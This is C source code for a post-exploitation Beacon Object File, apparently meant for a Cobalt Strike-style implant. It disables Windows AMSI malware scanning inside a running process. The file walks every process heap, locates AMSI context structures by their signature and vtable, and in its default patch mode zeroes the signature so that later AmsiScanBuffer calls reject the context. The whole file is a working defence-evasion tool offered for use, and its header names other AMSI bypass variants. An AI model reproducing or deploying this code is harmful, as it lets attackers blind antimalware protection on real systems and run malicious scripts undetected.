/*
 * bof-amsi-contextpatch [patch|scan]
 *
 * Patchless execution alternative for AMSI: walk the process heaps looking
 * for AMSI_CONTEXT allocations, validate that the block starts with the
 * "AMSI" signature (0x49534D41), and that its Antimalware pointer at +0x10
 * and the interface vtable at that object both point back into amsi.dll.
 * In patch mode the four-byte signature is corrupted, so AmsiScanBuffer's
 * context validation rejects the context instead of scanning content.
 *
 * This is deliberately separate from bof-amsipatch (AmsiScanBuffer code
 * patch) and bof-amsi-hwbp (hardware-breakpoint/VEH bypass).  It changes no
 * code bytes in amsi.dll.  Newer Windows 11 builds may not tag every context
 * with the "AMSI" signature, in which case scan will report zero matches.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#define AMSI_SIGNATURE 0x49534D41UL

typedef struct {
    unsigned char *base;
    SIZE_T size;
} AMSI_MODULE_RANGE;

typedef struct {
    int do_patch;
    int found;
    int patched;
    int heap_count;
    int heaps_walked;
    int heaps_failed;
    AMSI_MODULE_RANGE amsi;
} AMSI_CTX_SCAN;

static int in_module(const AMSI_MODULE_RANGE *r, ULONG_PTR p, SIZE_T len)
{
    if (!r->base || !r->size) return 0;
    if (p < (ULONG_PTR)r->base) return 0;
    if (p - (ULONG_PTR)r->base > r->size) return 0;
    if (len > r->size - (p - (ULONG_PTR)r->base)) return 0;
    return 1;
}

static int inspect_block(void *block, SIZE_T cb, AMSI_CTX_SCAN *s)
{
    unsigned char *b = (unsigned char *)block;
    DWORD sig = 0;
    ULONG_PTR app = 0, anti = 0, vtbl = 0, sessions = 0;

    if (!b || cb < 0x20 || !bof_mem_readable(b)) return 0;

    bof_memcpy(&sig, b, sizeof(sig));
    if (sig != AMSI_SIGNATURE) return 0;

    bof_memcpy(&app, b + 0x08, sizeof(app));
    bof_memcpy(&anti, b + 0x10, sizeof(anti));
    bof_memcpy(&sessions, b + 0x18, sizeof(sessions));

    /*
     * The IAntimalware interface object is usually heap allocated; its
     * vtable pointer (the object's first qword) must lie inside amsi.dll.
     */
    if (!anti || !bof_mem_readable((const void *)anti)) return 0;
    bof_memcpy(&vtbl, (const void *)anti, sizeof(vtbl));
    if (!in_module(&s->amsi, vtbl, sizeof(PVOID))) return 0;
    if (!bof_mem_readable((const void *)vtbl)) return 0;

    s->found++;
    BeaconPrintf(CALLBACK_OUTPUT,
                 "  [+] AMSI context @ %p  antimalware=%p vtable=%p sessions=%llu\n",
                 block, (void *)anti, (void *)vtbl,
                 (unsigned long long)sessions);
    if (app && bof_mem_readable((const void *)app)) {
        char appname[160];
        if (bof_w2a((const wchar_t *)app, appname, sizeof(appname)) > 0)
            BeaconPrintf(CALLBACK_OUTPUT, "      app     : %s\n", appname);
    }

    if (s->do_patch) {
        DWORD zero = 0;
        /* Heap allocations are writable; corrupting the signature is enough. */
        bof_memcpy(b, &zero, sizeof(zero));
        s->patched++;
        BeaconPrintf(CALLBACK_OUTPUT,
                     "      patched : signature cleared (context disabled)\n");
    }
    return 1;
}

static void walk_heap(HANDLE h, AMSI_CTX_SCAN *s)
{
    PROCESS_HEAP_ENTRY e;
    int locked;
    int guard = 0;

    locked = KERNEL32$HeapLock(h) ? 1 : 0;
    bof_memzero(&e, sizeof(e));
    while (KERNEL32$HeapWalk(h, &e)) {
        if (++guard > 5000000) break;
        if (!(e.wFlags & PROCESS_HEAP_ENTRY_BUSY)) continue;
        if (!e.lpData || e.cbData < 0x20) continue;
        inspect_block(e.lpData, e.cbData, s);
    }
    if (locked) KERNEL32$HeapUnlock(h);
}

void go(char *args, int alen)
{
    datap parser;
    char *action = (char *)"patch";
    int alen2 = 0;
    AMSI_CTX_SCAN s;
    HMODULE amsi = NULL;
    MODULEINFO mi;
    HANDLE *heaps = NULL;
    DWORD nheaps = 0, got = 0, i;

    if (args && alen > 0) {
        BeaconDataParse(&parser, args, alen);
        action = BeaconDataExtract(&parser, &alen2);
    }
    if (!action || !action[0]) action = (char *)"patch";

    bof_memzero(&s, sizeof(s));
    if (bof_stricmp(action, "scan") == 0) {
        s.do_patch = 0;
    } else if (bof_stricmp(action, "patch") == 0) {
        s.do_patch = 1;
    } else {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: amsi-contextpatch [patch|scan]\n");
        return;
    }

    amsi = KERNEL32$GetModuleHandleA("amsi.dll");
    if (!amsi) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] amsi.dll is not loaded; there is no AMSI context to patch\n");
        return;
    }
    bof_memzero(&mi, sizeof(mi));
    if (!PSAPI$GetModuleInformation(KERNEL32$GetCurrentProcess(), amsi,
                                    &mi, sizeof(mi))) {
        bof_error_win32("GetModuleInformation(amsi.dll)",
                        KERNEL32$GetLastError(),
                        "cannot determine the amsi.dll image range");
        return;
    }
    s.amsi.base = (unsigned char *)mi.lpBaseOfDll;
    s.amsi.size = (SIZE_T)mi.SizeOfImage;

    nheaps = KERNEL32$GetProcessHeaps(0, NULL);
    if (!nheaps || nheaps > 4096) {
        bof_error_win32("GetProcessHeaps", KERNEL32$GetLastError(),
                        "cannot enumerate process heaps");
        return;
    }
    heaps = (HANDLE *)KERNEL32$VirtualAlloc(NULL,
                (SIZE_T)nheaps * sizeof(HANDLE),
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!heaps) {
        bof_error_win32("VirtualAlloc(heaps)", KERNEL32$GetLastError(),
                        "cannot allocate the heap handle list");
        return;
    }
    got = KERNEL32$GetProcessHeaps(nheaps, heaps);
    if (got > nheaps) got = nheaps;
    s.heap_count = (int)got;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ AMSI context heap scan ================\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] amsi.dll: %p..%p, %lu process heap(s)\n",
                 s.amsi.base, s.amsi.base + s.amsi.size,
                 (unsigned long)got);

    for (i = 0; i < got; i++) {
        DWORD err;
        walk_heap(heaps[i], &s);
        s.heaps_walked++;
        err = KERNEL32$GetLastError();
        if (err != ERROR_NO_MORE_ITEMS && err != ERROR_SUCCESS)
            s.heaps_failed++;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] heaps walked: %d, heaps with non-end status: %d\n",
                 s.heaps_walked, s.heaps_failed);
    if (s.found == 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] no validated AMSI context found (newer builds may "
                     "not keep the AMSI tag)\n");
    } else if (s.do_patch) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] %d AMSI context(s) disabled; subsequent AmsiScanBuffer "
                     "calls reject the context\n", s.patched);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] the heap signature patch lasts for the process lifetime\n");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] scan only: %d AMSI context(s) found; use patch to disable\n",
                     s.found);
    }

    KERNEL32$VirtualFree(heaps, 0, MEM_RELEASE);
}
